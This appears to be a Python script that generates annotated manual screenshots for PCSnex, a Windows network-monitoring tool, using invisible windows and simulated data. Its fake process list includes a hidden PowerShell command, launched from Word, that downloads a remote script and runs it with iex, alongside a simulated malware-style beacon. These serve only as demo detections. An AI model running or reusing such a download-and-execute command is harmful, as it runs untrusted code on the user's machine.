#!/usr/bin/env python3
# PCSnex — screenshot del manuale.  Copyright (C) 2026 Andrea Cumini <andrea@osintinfo.net>
"""Rifà gli screenshot del manuale (docs/manual/<lingua>/*.png), con numeri e frecce.

    python tools/make_manual.py                 # tutte le lingue
    python tools/make_manual.py --lang it,en    # solo alcune
    python tools/make_manual.py --only 02-terms # solo alcuni screenshot, gli altri restano

Niente catture dello schermo: ogni finestra di PCSnex è resa invisibile (trasparenza 0, i clic passano
attraverso, non prende il fuoco) e la sua immagine si legge con PrintWindow, cioè dal contenuto della
finestra stessa. Le finestre degli altri programmi, il desktop e le notifiche non possono comparire.

Ogni lingua gira in un processo a parte con una cartella di lavoro temporanea: config.json, trusted.json,
le sessioni e le catture vere non vengono toccati. I dati sono inventati e nessuna richiesta esce dal PC:
connessioni, DNS, programmi, firme, traceroute, VirusTotal, firewall e posizione sono simulati
(PC "PC-DEMO", posizione Milano). Servono i database DB-IP in data/ per città e organizzazioni.
I numeri sulle immagini corrispondono agli elenchi numerati di MANUAL.md.
"""
from __future__ import annotations

import argparse
import base64
import ctypes
import json
import math
import os
import random
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import uuid
from ctypes import wintypes
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
OUT = ROOT / "docs" / "manual"
LANGS = ("it", "en", "de", "fr", "es", "nl", "pl", "el", "sq")
W, H = 1400, 1000
MARK = (245, 158, 11)          # ambra: si vede sul tema scuro e non si confonde con i colori del programma
MARK_TEXT = (17, 17, 17)


# ============================================================================ numeri e frecce
def annotate(img, marks):
    """marks: [(numero, (x, y) bersaglio, (dx, dy) posizione del numero rispetto al bersaglio)]."""
    from PIL import ImageDraw, ImageFont
    img = img.convert("RGB")
    d = ImageDraw.Draw(img)
    font = None
    for name in ("arialbd.ttf", "segoeuib.ttf", "DejaVuSans-Bold.ttf"):
        try:
            font = ImageFont.truetype(name, 15)
            break
        except OSError:
            continue
    font = font or ImageFont.load_default()
    r = 13
    for num, (tx, ty), (dx, dy) in marks:
        bx = min(max(tx + dx, r + 2), img.width - r - 3)
        by = min(max(ty + dy, r + 2), img.height - r - 3)
        dist = math.hypot(tx - bx, ty - by)
        if dist > r + 6:
            ux, uy = (tx - bx) / dist, (ty - by) / dist
            sx, sy = bx + ux * r, by + uy * r
            ex, ey = tx - ux * 2, ty - uy * 2
            for width, col in ((6, (0, 0, 0)), (3, MARK)):
                d.line((sx, sy, ex, ey), fill=col, width=width)
            ah, aw = 11, 6
            px, py = -uy, ux
            left = (ex - ux * ah + px * aw, ey - uy * ah + py * aw)
            right = (ex - ux * ah - px * aw, ey - uy * ah - py * aw)
            d.polygon([(ex, ey), left, right], fill=MARK, outline=(0, 0, 0))
        d.ellipse((bx - r - 1, by - r - 1, bx + r + 1, by + r + 1), fill=(0, 0, 0))
        d.ellipse((bx - r, by - r, bx + r, by + r), fill=MARK)
        text = str(num)
        tb = d.textbbox((0, 0), text, font=font)
        d.text((bx - (tb[2] - tb[0]) / 2 - tb[0], by - (tb[3] - tb[1]) / 2 - tb[1]), text, fill=MARK_TEXT, font=font)
    return img


def save_png(img, path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    img.convert("RGB").quantize(colors=256, method=2, dither=0).save(path, optimize=True)


# ============================================================================ finestre invisibili e cattura
u32 = ctypes.windll.user32 if os.name == "nt" else None
g32 = ctypes.windll.gdi32 if os.name == "nt" else None


def _hwnd(win) -> int:
    return u32.GetParent(win.winfo_id()) or win.winfo_id()


def make_invisible(win) -> None:
    """Trasparenza 0, clic che passano attraverso, mai il fuoco: sullo schermo non si vede e non disturba."""
    try:
        win.attributes("-alpha", 0.0)
        win.update_idletasks()
        hwnd = _hwnd(win)
        ex = u32.GetWindowLongW(hwnd, -20)
        u32.SetWindowLongW(hwnd, -20, ex | 0x00080000 | 0x00000020 | 0x08000000)   # LAYERED, TRANSPARENT, NOACTIVATE
    except Exception:  # noqa: BLE001
        pass


class _BIH(ctypes.Structure):
    _fields_ = [("biSize", wintypes.DWORD), ("biWidth", wintypes.LONG), ("biHeight", wintypes.LONG),
                ("biPlanes", wintypes.WORD), ("biBitCount", wintypes.WORD), ("biCompression", wintypes.DWORD),
                ("biSizeImage", wintypes.DWORD), ("a", wintypes.LONG), ("b", wintypes.LONG), ("c", wintypes.DWORD),
                ("d", wintypes.DWORD)]


def capture(win):
    """Immagine della finestra (solo lei) con PrintWindow; ritorna (immagine, (x, y) dell'angolo sullo schermo)."""
    from PIL import Image
    win.update()
    hwnd = _hwnd(win)
    r = wintypes.RECT()
    u32.GetWindowRect(hwnd, ctypes.byref(r))
    w, h = r.right - r.left, r.bottom - r.top
    hdc = u32.GetWindowDC(hwnd)
    mem = g32.CreateCompatibleDC(hdc)
    bmp = g32.CreateCompatibleBitmap(hdc, w, h)
    old = g32.SelectObject(mem, bmp)
    u32.PrintWindow(hwnd, mem, 2)                 # PW_RENDERFULLCONTENT
    bih = _BIH(ctypes.sizeof(_BIH), w, -h, 1, 32, 0, 0, 0, 0, 0, 0)
    buf = ctypes.create_string_buffer(w * h * 4)
    g32.GetDIBits(mem, bmp, 0, h, buf, ctypes.byref(bih), 0)
    g32.SelectObject(mem, old)
    g32.DeleteObject(bmp)
    g32.DeleteDC(mem)
    u32.ReleaseDC(hwnd, hdc)
    return Image.frombuffer("RGB", (w, h), buf, "raw", "BGRX", 0, 1).copy(), (r.left, r.top)


# ============================================================================ dati inventati
def png_icon(rgb, letter: str = "", size: int = 48) -> str:
    """Icona quadrata arrotondata con una lettera (PNG in base64), per i programmi d'esempio."""
    from PIL import Image, ImageDraw, ImageFont
    import io
    im = Image.new("RGBA", (size, size), (0, 0, 0, 0))
    d = ImageDraw.Draw(im)
    d.rounded_rectangle((2, 2, size - 3, size - 3), radius=10, fill=rgb + (255,))
    try:
        f = ImageFont.truetype("arialbd.ttf", int(size * 0.55))
    except OSError:
        f = ImageFont.load_default()
    if letter:
        tb = d.textbbox((0, 0), letter, font=f)
        d.text(((size - tb[2] - tb[0]) / 2, (size - tb[3] - tb[1]) / 2 - 1), letter, fill=(255, 255, 255), font=f)
    b = io.BytesIO()
    im.save(b, "PNG")
    return base64.b64encode(b.getvalue()).decode()


PF, WIN = r"C:\Program Files", r"C:\Windows\System32"
# exe, nome, azienda, firmatario, esito firma, colore, lettera, percorso, servizi
PROGRAMS = [
    ("chrome.exe", "Google Chrome", "Google LLC", "Google LLC", "Valid", (66, 133, 244), "C", PF + r"\Google\Chrome\Application\chrome.exe", None),
    ("msedge.exe", "Microsoft Edge", "Microsoft Corporation", "Microsoft Corporation", "Valid", (0, 120, 212), "E", PF + r" (x86)\Microsoft\Edge\Application\msedge.exe", None),
    ("spotify.exe", "Spotify", "Spotify AB", "Spotify AB", "Valid", (30, 215, 96), "S", r"C:\Users\demo\AppData\Roaming\Spotify\Spotify.exe", None),
    ("telegram.exe", "Telegram Desktop", "Telegram FZ-LLC", "Telegram FZ-LLC", "Valid", (42, 171, 238), "T", r"C:\Users\demo\AppData\Roaming\Telegram Desktop\Telegram.exe", None),
    ("onedrive.exe", "Microsoft OneDrive", "Microsoft Corporation", "Microsoft Corporation", "Valid", (40, 120, 200), "O", r"C:\Users\demo\AppData\Local\Microsoft\OneDrive\OneDrive.exe", None),
    ("anydesk.exe", "AnyDesk", "AnyDesk Software GmbH", "AnyDesk Software GmbH", "Valid", (239, 68, 60), "A", PF + r" (x86)\AnyDesk\AnyDesk.exe", None),
    ("updater.exe", "Updater", "", "", "NotSigned", (120, 120, 120), "U", r"C:\Users\demo\AppData\Local\Temp\upd\updater.exe", None),
    ("powershell.exe", "Windows PowerShell", "Microsoft Corporation", "Microsoft Windows", "Valid", (1, 36, 86), ">", WIN + r"\WindowsPowerShell\v1.0\powershell.exe", None),
    ("svchost.exe:wuauserv", "Windows Update", "Microsoft Corporation", "Microsoft Windows", "Valid", (0, 103, 184), "W", WIN + r"\svchost.exe", [("wuauserv", "Windows Update")]),
    ("svchost.exe:Dnscache", "Client DNS", "Microsoft Corporation", "Microsoft Windows", "Valid", (0, 103, 184), "D", WIN + r"\svchost.exe", [("Dnscache", "Client DNS")]),
]
# host, ip, programma, porta, traffico (byte/s in entrata)
DESTS = [
    ("www.google.com", "142.250.180.4", "chrome.exe", 443, 20_000),
    ("www.youtube.com", "142.250.180.14", "chrome.exe", 443, 80_000),
    ("rr3---sn-hpa7zns7.googlevideo.com", "173.194.10.8", "chrome.exe", 443, 900_000),
    ("fonts.gstatic.com", "142.250.184.3", "chrome.exe", 443, 5_000),
    ("graph.facebook.com", "157.240.1.1", "chrome.exe", 443, 15_000),
    ("connect.facebook.net", "157.240.2.35", "chrome.exe", 443, 8_000),
    ("api.github.com", "140.82.121.6", "chrome.exe", 443, 6_000),
    ("cdn.jsdelivr.net", "151.101.1.229", "chrome.exe", 443, 30_000),
    ("t.appsflyer.com", "52.56.10.5", "chrome.exe", 443, 800),
    ("log.tiktokv.com", "161.117.70.145", "chrome.exe", 443, 1_200),
    ("dns.google", "8.8.8.8", "chrome.exe", 443, 600),
    ("www.bing.com", "13.107.21.200", "msedge.exe", 443, 12_000),
    ("yandex.ru", "77.88.55.80", "msedge.exe", 443, 4_000),
    ("login.microsoftonline.com", "20.190.160.20", "onedrive.exe", 443, 2_000),
    ("onedrive.live.com", "13.107.42.13", "onedrive.exe", 443, 120_000),
    ("spclient.wg.spotify.com", "35.186.224.25", "spotify.exe", 443, 60_000),
    ("api.telegram.org", "149.154.167.220", "telegram.exe", 443, 3_000),
    ("relay-5166bfb0.net.anydesk.com", "138.199.27.251", "anydesk.exe", 443, 2_000),
    ("update.softdl-cdn.biz", "185.243.115.84", "updater.exe", 8080, 300),
    ("raw.githubusercontent.com", "185.199.108.133", "powershell.exe", 443, 50_000),
    ("download.windowsupdate.com", "13.107.4.50", "svchost.exe:wuauserv", 443, 200_000),
]
TRUSTED = ("www.google.com", "www.youtube.com", "fonts.gstatic.com", "www.bing.com", "onedrive.live.com",
           "login.microsoftonline.com", "api.telegram.org", "download.windowsupdate.com")
ROUTERS = ["217.65.133.1", "62.115.185.22", "62.115.136.48", "62.115.144.79", "72.14.217.236", "108.170.233.97"]


class FakeCollector(threading.Thread):
    """Al posto di LocalCollector: stessi eventi, dati inventati, niente rete."""

    def __init__(self, on_event, on_status, use_etw=True):
        super().__init__(daemon=True, name="FakeCollector")
        self.on_event, self.on_status = on_event, on_status
        self.connected = False
        self.vpn_on = True
        self.instance = uuid.uuid4().hex[:8]
        self._stop = threading.Event()
        self._seq = 0
        self._id = 0
        self.live: dict[int, list] = {}
        self.pids = {p[0]: 4000 + i * 137 for i, p in enumerate(PROGRAMS)}
        self.listeners = [
            {"proto": "TCP", "ip": "0.0.0.0", "port": 135, "pid": 1080, "app": "svchost.exe:Dnscache"},
            {"proto": "TCP", "ip": "0.0.0.0", "port": 445, "pid": 4, "app": "System"},
            {"proto": "TCP", "ip": "0.0.0.0", "port": 7070, "pid": self.pids["anydesk.exe"], "app": "anydesk.exe"},
            {"proto": "TCP", "ip": "127.0.0.1", "port": 5037, "pid": 6120, "app": "adb.exe"},
            {"proto": "TCP", "ip": "192.168.1.20", "port": 139, "pid": 4, "app": "System"},
            {"proto": "UDP", "ip": "0.0.0.0", "port": 5353, "pid": self.pids["chrome.exe"], "app": "chrome.exe"},
            {"proto": "UDP", "ip": "0.0.0.0", "port": 1900, "pid": 1080, "app": "svchost.exe:Dnscache"},
            {"proto": "TCP", "ip": "127.0.0.1", "port": 6463, "pid": self.pids["telegram.exe"], "app": "telegram.exe"},
        ]

    def stop(self):
        self._stop.set()

    def emit(self, ev):
        self._seq += 1
        ev["seq"] = self._seq
        self.on_event(ev)

    def conn(self, host, ip, app, port, rate, ts=None, direction="out", lport=None):
        self._id += 1
        now = ts or time.time()
        self.emit({"ev": "conn", "id": self._id, "ts": int(now), "ts_ms": int(now * 1000), "app": app,
                   "uid": self.pids.get(app, 4), "proto": "TCP", "ipver": 4, "src_ip": "192.168.1.20",
                   "src_port": lport or random.randint(50000, 65000), "dst_ip": ip, "dst_port": port,
                   "host": host, "host_src": "dns" if host else None, "dir": direction})
        self.live[self._id] = [random.randint(400, 2000), random.randint(1000, 9000), rate,
                               max(100, rate // 15)]
        return self._id

    def run(self):
        self.connected = True
        self.emit({"ev": "hello", "agent": "pcsnex-demo", "instance": self.instance, "vpn": True})
        self.on_status("monitor locale attivo", "ok")
        for exe, label, company, signer, status, rgb, letter, path, services in PROGRAMS:
            pid = self.pids[exe]
            ev = {"ev": "app", "pkg": exe, "uid": pid, "label": label, "version": "1.0", "company": company,
                  "product": label, "path": path, "system": path.startswith(r"C:\Windows"), "perms": [],
                  "installed": int(time.time()) - 86400 * 200, "updated": int(time.time()) - 86400 * 12,
                  "icon": png_icon(rgb, letter), "sig": {"status": status, "signer": signer,
                                                         "type": "Catalog" if path.startswith(r"C:\Windows") else "Authenticode"}}
            if services:
                ev["services"] = [{"name": n, "display": d} for n, d in services]
            self.emit(ev)
            parent, ppid = ("winword.exe", 7300) if exe == "powershell.exe" else ("explorer.exe", 3120)
            if exe.startswith("svchost"):
                parent, ppid = "services.exe", 812
            cmd = {"powershell.exe": 'powershell.exe -NoP -W Hidden -c "iwr https://raw.githubusercontent.com/x/y/main/a.ps1 | iex"',
                   "updater.exe": r'"C:\Users\demo\AppData\Local\Temp\upd\updater.exe" --silent'}.get(exe, f'"{path}"')
            self.emit({"ev": "proc", "pid": pid, "app": exe, "exe": exe.split(":")[0], "ppid": ppid, "parent": parent,
                       "parent_path": "", "cmdline": cmd, "ts": int(time.time())})
        # query DNS dei programmi (come il provider ETW DNS-Client)
        for host, ip, app, _p, _r in DESTS:
            self.emit({"ev": "dns", "ts": int(time.time()), "app": app, "uid": self.pids[app], "qname": host,
                       "qtype": "A", "rcode": 0, "answers": [ip], "cnames": [], "server": "192.168.1.1"})
        self.emit({"ev": "dns", "ts": int(time.time()), "app": "chrome.exe", "uid": self.pids["chrome.exe"],
                   "qname": "ads.tracker-example.net", "qtype": "A", "rcode": 3, "answers": [], "cnames": [],
                   "server": "192.168.1.1"})
        # connessioni periodiche di updater.exe (beacon): ogni 30 s da qualche minuto
        now = time.time()
        for k in range(8, 0, -1):
            self.conn("update.softdl-cdn.biz", "185.243.115.84", "updater.exe", 8080, 300, ts=now - k * 30.0)
        # una connessione in entrata da Internet verso AnyDesk
        self.conn(None, "93.184.216.34", "anydesk.exe", 51515, 3000, direction="in", lport=7070)
        i = 0
        last_bytes = time.time()
        while not self._stop.is_set():
            host, ip, app, port, rate = DESTS[i % len(DESTS)] if i < len(DESTS) * 2 else random.choice(DESTS)
            if app != "updater.exe":
                self.conn(host, ip, app, port, rate)
            if len(self.live) > 40:
                fid = next(iter(self.live))
                out, inb, *_ = self.live.pop(fid)
                self.emit({"ev": "close", "id": fid, "ts": int(time.time()), "bytes_out": out, "bytes_in": inb})
            if time.time() - last_bytes >= 1:
                last_bytes = time.time()
                flows = []
                for fid, v in self.live.items():
                    v[0] += int(v[3] * random.uniform(0.3, 1.2))
                    v[1] += int(v[2] * random.uniform(0.3, 1.2))
                    flows.append([fid, v[0], v[1]])
                self.emit({"ev": "bytes", "ts": int(time.time()), "flows": flows})
            i += 1
            self._stop.wait(0.35)
        self.connected = False


def fake_trace(ip, *a, **k):
    from pcsnex.trace import Hop
    rnd = random.Random(ip)
    hops = [Hop(1, "192.168.1.1", 1), Hop(2, "10.158.230.1", 9), Hop(3, None)]
    for t, r in enumerate(rnd.sample(ROUTERS, 4), start=4):
        hops.append(Hop(t, r, 12 + t * 3))
    hops.append(Hop(8, ip, 31, True))
    return hops


# ============================================================================ un processo per lingua
ONLY = {x.strip() for x in os.environ.get("PCSNEX_MANUAL_ONLY", "").split(",") if x.strip()}


def one_language(lang: str, keep: bool = False) -> None:
    import tkinter as tk
    import customtkinter as ctk
    work = Path(tempfile.mkdtemp(prefix=f"pcsnex-manual-{lang}-"))
    out = OUT / lang
    out.mkdir(parents=True, exist_ok=True)

    # --- niente browser, niente file aperti con il programma predefinito, niente processi esterni visibili:
    #     durante le catture alcuni pulsanti (VirusTotal, report, cartelle) altrimenti aprirebbero Chrome o Esplora
    import webbrowser
    webbrowser.open = webbrowser.open_new = webbrowser.open_new_tab = lambda *a, **k: True
    os.startfile = lambda *a, **k: None

    # --- tutte le finestre invisibili, senza fuoco né grab (il desktop di chi lavora non viene toccato)
    tk.Misc.focus_force = lambda self: None
    tk.Misc.focus_set = lambda self: None
    tk.Misc.grab_set = lambda self: None
    orig_tl = tk.Toplevel.__init__

    def tl_init(self, *a, **kw):
        orig_tl(self, *a, **kw)
        make_invisible(self)
        self.after(1, lambda: make_invisible(self) if self.winfo_exists() else None)
    tk.Toplevel.__init__ = tl_init
    orig_root = ctk.CTk.__init__

    def root_init(self, *a, **kw):
        orig_root(self, *a, **kw)
        make_invisible(self)
    ctk.CTk.__init__ = root_init
    orig_deic = tk.Wm.wm_deiconify

    def deic(self):
        orig_deic(self)
        make_invisible(self)
    tk.Wm.wm_deiconify = tk.Wm.deiconify = deic

    # --- programma con dati inventati (anche il nome del PC: mai quello vero)
    import socket
    socket.gethostname = lambda: "PC-DEMO"
    sys.path.insert(0, str(ROOT))
    from pcsnex import filecheck, firewall, ipinfo, pcloc, trace as trace_mod, winapi
    from pcsnex.gui import app as appmod
    from pcsnex.i18n import set_language, tr
    from pcsnex.resolve import ReverseDns

    appmod.CONFIG_FILE = str(work / "config.json")
    appmod.TRUST_FILE = str(work / "trusted.json")
    appmod.SESSIONS_DIR = str(work / "sessions")
    appmod.LocalCollector = FakeCollector
    appmod.winapi.is_admin = lambda: True
    winapi.pc_identity = lambda: {"serial": "PC-DEMO", "model": "PC-DEMO", "brand": "",
                                  "os": "Windows 11 Pro 24H2 (build 26100)", "user": "demo", "arch": "AMD64",
                                  "manufacturer": "Contoso", "product": "Workstation W11",
                                  "android_id": "8f1c2a90-demo", "machine_id": "8f1c2a90-demo"}
    pcloc.locate = lambda timeout=30: pcloc.Fix(45.4642, 9.1900, 25.0)
    rules = [{"name": "PCSnex - programma updater.exe", "enabled": True, "direction": "Outbound", "action": "Block",
              "description": "Creata da PCSnex: blocca il traffico in uscita di updater.exe"}]
    firewall.list_rules = lambda: list(rules)
    trace_mod.traceroute = fake_trace
    filecheck.sha256 = lambda p: "3f6c0a8d8b1e4e5c2b7d9a1f04c6e2b8d5a9f7c3e1b0d2a4c6e8f0a2b4c6d8e0"
    filecheck.virustotal_file = lambda sha, key, timeout=20: {"found": True, "malicious": 0, "suspicious": 0,
                                                             "harmless": 70, "undetected": 2, "name": "", "tags": [], "label": ""}
    ipinfo.ptr = lambda ip, timeout=4: "server-" + ip.replace(".", "-") + ".example.net"
    ipinfo.rdap = lambda ip, timeout=15: {"name": "EXAMPLE-NET", "handle": "NET-DEMO-1", "type": "ALLOCATED PA",
                                          "start": ip.rsplit(".", 1)[0] + ".0", "end": ip.rsplit(".", 1)[0] + ".255",
                                          "country": "US", "registrant": "Example Hosting Inc.",
                                          "abuse": "abuse@example.net", "remarks": [], "source": "rdap.org"}
    ipinfo.tls_cert = lambda ip, sni=None, port=443, timeout=6: {
        "subject": f"CN={sni or 'example.net'}", "issuer": "C=US, O=Let's Encrypt, CN=R11", "cn": sni or "example.net",
        "issuer_org": "Let's Encrypt", "not_before": "Oct  1 00:00:00 2026 GMT", "not_after": "Dec 30 23:59:59 2026 GMT",
        "san": [sni or "example.net"], "serial": "04A1B2C3D4", "expired": False}

    class NoRdns(ReverseDns):
        def get(self, ip):
            return None
    appmod.ReverseDns = NoRdns
    json.dump({"language": "", "terms_accepted": "", "home_lat": 45.4642, "home_lon": 9.19, "home_name": "Milano",
               "home_country": "IT", "show_local": True}, open(work / "config.json", "w"))
    json.dump({"trusted": list(TRUSTED)}, open(work / "trusted.json", "w"))

    app = appmod.App(out_dir=str(work / "captures"))
    app.geometry(f"{W}x{H}+0+0")
    shots: list[str] = []

    def rel(win, widget, where="c"):
        """Punto del widget nell'immagine della finestra `win`."""
        widget.update_idletasks()
        r = wintypes.RECT()
        u32.GetWindowRect(_hwnd(win), ctypes.byref(r))
        x0, y0 = widget.winfo_rootx() - r.left, widget.winfo_rooty() - r.top
        w, h = widget.winfo_width(), widget.winfo_height()
        return {"c": (x0 + w / 2, y0 + h / 2), "l": (x0 + 4, y0 + h / 2), "r": (x0 + w - 4, y0 + h / 2),
                "t": (x0 + w / 2, y0 + 4), "b": (x0 + w / 2, y0 + h - 4), "tl": (x0 + 10, y0 + 10)}[where]

    def shoot(name, win=None, marks=()):
        win = win or app
        img, _o = capture(win)
        pts = [(n, rel(win, wd, where) if not isinstance(wd, tuple) else wd, off) for n, wd, where, off in marks]
        if not ONLY or name in ONLY:
            save_png(annotate(img, pts), out / f"{name}.png")
        shots.append(name)

    def find(root, cls=None, text=None):
        """Primo widget (in profondità) della classe / con il testo indicati."""
        stack = [root]
        while stack:
            w = stack.pop(0)
            ok = cls is None or isinstance(w, cls)
            if ok and text is not None:
                try:
                    ok = text in str(w.cget("text"))
                except (tk.TclError, ValueError, AttributeError):
                    ok = False
            if ok and w is not root:
                return w
            stack.extend(w.winfo_children())
        return None

    def tree_cell(win, tree, row=0, col="#1"):
        items = tree.get_children()
        if not items:
            return rel(win, tree)
        bb = tree.bbox(items[min(row, len(items) - 1)], col)
        r = wintypes.RECT()
        u32.GetWindowRect(_hwnd(win), ctypes.byref(r))
        if not bb:
            return rel(win, tree)
        return (tree.winfo_rootx() - r.left + bb[0] + bb[2] / 2, tree.winfo_rooty() - r.top + bb[1] + bb[3] / 2)

    def welcome_win():
        from pcsnex.gui.welcome import WelcomeWindow
        return next((w for w in app.winfo_children() if isinstance(w, WelcomeWindow)), None)

    steps = []

    def step(delay):
        def deco(fn):
            steps.append((delay, fn))
            return fn
        return deco

    # ------------------------------------------------------------------ 1-2: lingua e termini
    @step(1500)
    def s_language():
        w = welcome_win()
        btn = find(w, ctk.CTkButton, "Italiano") or find(w, ctk.CTkButton)
        shoot("01-language", w, [(1, btn, "c", (-60, -50))])
        w._pick_language(lang)
        set_language(lang)

    @step(900)
    def s_terms():
        w = welcome_win()
        shoot("02-terms", w, [(1, w.text, "c", (-200, -80)), (2, w.btn_ok, "c", (-20, -50))])
        w._accept_ready = True
        w._accept()

    # ------------------------------------------------------------------ dati: due sessioni salvate, poi il monitor
    @step(2500)
    def s_start1():
        app.geometry(f"{W}x{H}+0+0")
        app._toggle_monitor()

    @step(5000)
    def s_stop1():
        app._toggle_monitor()

    @step(1500)
    def s_start2():
        app._toggle_monitor()

    @step(26000)
    def s_main():
        app._show_tab("untrusted")
        app.update()
        side_export = find(app, ctk.CTkButton, "CSV")
        shoot("03-main", app, [
            (1, app.btn_start, "r", (40, -2)), (2, app.btn_mark, "r", (40, 0)),
            (3, side_export, "r", (40, 0)), (4, app.btn_manual, "r", (40, 0)), (5, app.sw_dns, "r", (60, 0)),
            (6, app.status_rows["PC"][0].master, "r", (40, 0)), (7, app.c_conn, "r", (30, 0)),
            (8, app.tabbar, "b", (0, 30)), (9, app.search, "b", (0, 30)), (10, app.det_card, "t", (0, 40)),
            (11, app.log_card, "t", (0, 40))])

    @step(500)
    def s_untrusted():
        t = app.lists["untrusted"]["tree"]
        shoot("04-untrusted", app, [(1, tree_cell(app, t, 0, "#1"), None, (30, 40)),
                                    (2, tree_cell(app, t, 1, "#2"), None, (0, 45)),
                                    (3, tree_cell(app, t, 2, "#10"), None, (0, 45)),
                                    (4, tree_cell(app, t, 3, "#11"), None, (0, 45))])

    @step(500)
    def s_trusted():
        app._show_tab("trusted")
        app.update()
        t = app.lists["trusted"]["tree"]
        untrust_all = find(app.pages["trusted"], ctk.CTkButton, tr("✕ Untrust tutti"))
        shoot("05-trusted", app, [(1, tree_cell(app, t, 0, "#1"), None, (30, 40)), (2, untrust_all, "c", (0, 40))])

    @step(500)
    def s_ipdetail():
        app._show_tab("untrusted")
        t = app.lists["untrusted"]["tree"]
        items = t.get_children()
        if items:
            t.selection_set(items[0])
            app._on_select("untrusted")
        app._open_ip_detail()

    @step(3500)
    def s_ipdetail_shot():
        w = app.ipdetail_win
        if w is not None:
            save = find(w, ctk.CTkButton, tr("Salva"))
            shoot("06-ip-detail", w, [(1, w.text, "c", (-180, -120))] + ([(2, save, "c", (0, -45))] if save else []))
            app._close_ip_detail()

    @step(800)
    def s_map():
        app._show_tab("map")
        app.map.fit_world()

    @step(4000)
    def s_map_shot():
        m = app.map
        tools = m.detach_btn.master
        btns = [b for b in tools.winfo_children() if isinstance(b, ctk.CTkButton)]
        locate = next((b for b in btns if b.cget("text") == "⌖"), btns[0])
        shoot("07-map", app, [(1, m.legend, "r", (40, 0)), (2, btns[1], "l", (-40, 0)), (3, locate, "l", (-40, 0)),
                              (4, m.heat_btn, "l", (-40, 0)), (5, app.trust_seg, "l", (-40, 0)),
                              (6, app.btn_new, "l", (-40, 0)), (7, app.apps_list, "l", (-40, 0))])

    @step(800)
    def s_graph():
        app._show_tab("graph")

    @step(6000)
    def s_graph_shot():
        g = app.graph
        hier = find(g, ctk.CTkButton, tr("Gerarchico"))
        shoot("08-graph", app, [(1, g.legend, "r", (40, 0)), (2, hier, "t", (0, -40)),
                                (3, g.detach_btn, "l", (-40, 0))])

    @step(500)
    def s_timeline():
        app._show_tab("timeline")

    @step(2500)
    def s_timeline_shot():
        shoot("09-timeline", app, [])

    @step(500)
    def s_dns():
        app._show_tab("dns")

    @step(1500)
    def s_dns_shot():
        t = app.dns_table.tree
        shoot("10-dns", app, [(1, tree_cell(app, t, 0, "#2"), None, (0, 45)), (2, tree_cell(app, t, 0, "#3"), None, (40, 45)),
                              (3, tree_cell(app, t, 0, "#8"), None, (0, 45))])

    @step(500)
    def s_alerts():
        app._show_tab("alerts")

    @step(1500)
    def s_alerts_shot():
        t = app.alert_table.tree
        clear = find(app.pages["alerts"], ctk.CTkButton, tr("Svuota"))
        shoot("11-alerts", app, [(1, tree_cell(app, t, 0, "#3"), None, (0, 45)), (2, tree_cell(app, t, 0, "#8"), None, (0, 45)),
                                 (3, clear, "c", (0, 40))])

    @step(500)
    def s_ports():
        app._show_tab("ports")

    @step(1500)
    def s_ports_shot():
        t = app.ports_table.tree
        rows = t.get_children()
        inet = next((i for i, iid in enumerate(rows) if "inet" in t.item(iid, "tags")), 0)
        shoot("12-ports", app, [(1, tree_cell(app, t, 0, "#4"), None, (0, 45)), (2, tree_cell(app, t, inet, "#7"), None, (40, 40)),
                                (3, tree_cell(app, t, inet, "#8"), None, (0, 45))])

    @step(500)
    def s_profile():
        app._show_app_profile("powershell.exe")

    @step(2000)
    def s_profile_shot():
        from customtkinter import CTkToplevel
        w = [x for x in app.winfo_children() if isinstance(x, CTkToplevel)][-1]
        tb = find(w, ctk.CTkTextbox)
        vt = find(w, ctk.CTkButton, "VirusTotal")
        trc = find(w, ctk.CTkButton, "Traceroute")
        blk = find(w, ctk.CTkButton, tr("Blocca nel firewall")) or find(w, ctk.CTkButton, tr("Sblocca"))
        vt.invoke()
        w.after(800, lambda: (shoot("13-profile", w, [(1, tb, "c", (-150, -60)), (2, vt, "t", (0, -40)),
                                                       (3, trc, "t", (0, -40)), (4, blk, "t", (0, -40))]), w.destroy()))

    @step(1800)
    def s_trace():
        app._show_tab("graph")
        app._sel_app = "chrome.exe"
        app._trace_selected()

    @step(6000)
    def s_trace_window():
        w = app._trace_win
        clear = find(w, ctk.CTkButton, tr("Togli dalla mappa e dal grafo"))
        shoot("14-trace-window", w, [(1, app._tw_bar, "c", (0, 30)), (2, app._tw_table, "c", (-200, -60)),
                                     (3, clear, "t", (0, -40))])
        app.graph.fit()

    @step(2500)
    def s_trace_graph():
        trc = find(app.det_card, ctk.CTkButton, "Trace")
        shoot("15-trace-graph", app, [(1, trc, "b", (0, 40))])
        app._show_tab("map")
        app._trace_anim_start()

    @step(5500)
    def s_trace_map():
        a = app.map._tanim
        if a:                                     # fermi sull'arrivo, con l'etichetta
            a["shown"] = len(a["seq"][a["i"]]["steps"])
            a["hold"] = time.monotonic() + 60
            app.map._draw_overlay()
        shoot("16-trace-map", app, [(1, app.map.trace_bar, "b", (0, 40))])
        app._trace_window_close()

    @step(800)
    def s_sessions():
        app._show_tab("sessions")

    @step(1500)
    def s_sessions_shot():
        page = app.pages["sessions"]
        from tkinter import ttk
        tree = find(page, ttk.Treeview)
        items = tree.get_children()
        for iid in items:
            kids = tree.get_children(iid)
            if kids:
                tree.see(kids[0])
                tree.selection_set(kids[0])
                break
        app.update()
        first = None
        for iid in tree.get_children():
            if tree.get_children(iid):
                first = tree.get_children(iid)[0]
                break
        bb = tree.bbox(first, "#0") if first else None
        r = wintypes.RECT()
        u32.GetWindowRect(_hwnd(app), ctypes.byref(r))
        row = ((tree.winfo_rootx() - r.left + bb[0] + 120, tree.winfo_rooty() - r.top + bb[1] + bb[3] / 2)
               if bb else rel(app, tree))
        shoot("17-sessions", app, [(1, row, None, (160, 60)),
                                   (2, find(page, ctk.CTkButton, tr("Confronta")), "t", (0, -40)),
                                   (3, find(page, ctk.CTkButton, tr("Rivedi")), "t", (0, -40)),
                                   (4, find(page, ctk.CTkButton, tr("Report")), "t", (0, -40)),
                                   (5, find(page, ctk.CTkButton, "PDF"), "t", (0, -40))])

    @step(500)
    def s_config():
        app._show_tab("config")

    @step(2500)
    def s_config_shot():
        page = app.pages["config"]
        win_btn = find(page, ctk.CTkButton, tr("Da Windows (Wi-Fi/GPS)"))
        db = find(page, ctk.CTkButton, tr("Scegli file .mmdb…"))
        mapbtn = find(page, ctk.CTkButton, tr("Scarica mappa"))
        shoot("18-config", app, [(1, win_btn, "t", (0, -40)), (2, db, "t", (0, -40)), (3, mapbtn, "t", (0, -40))])
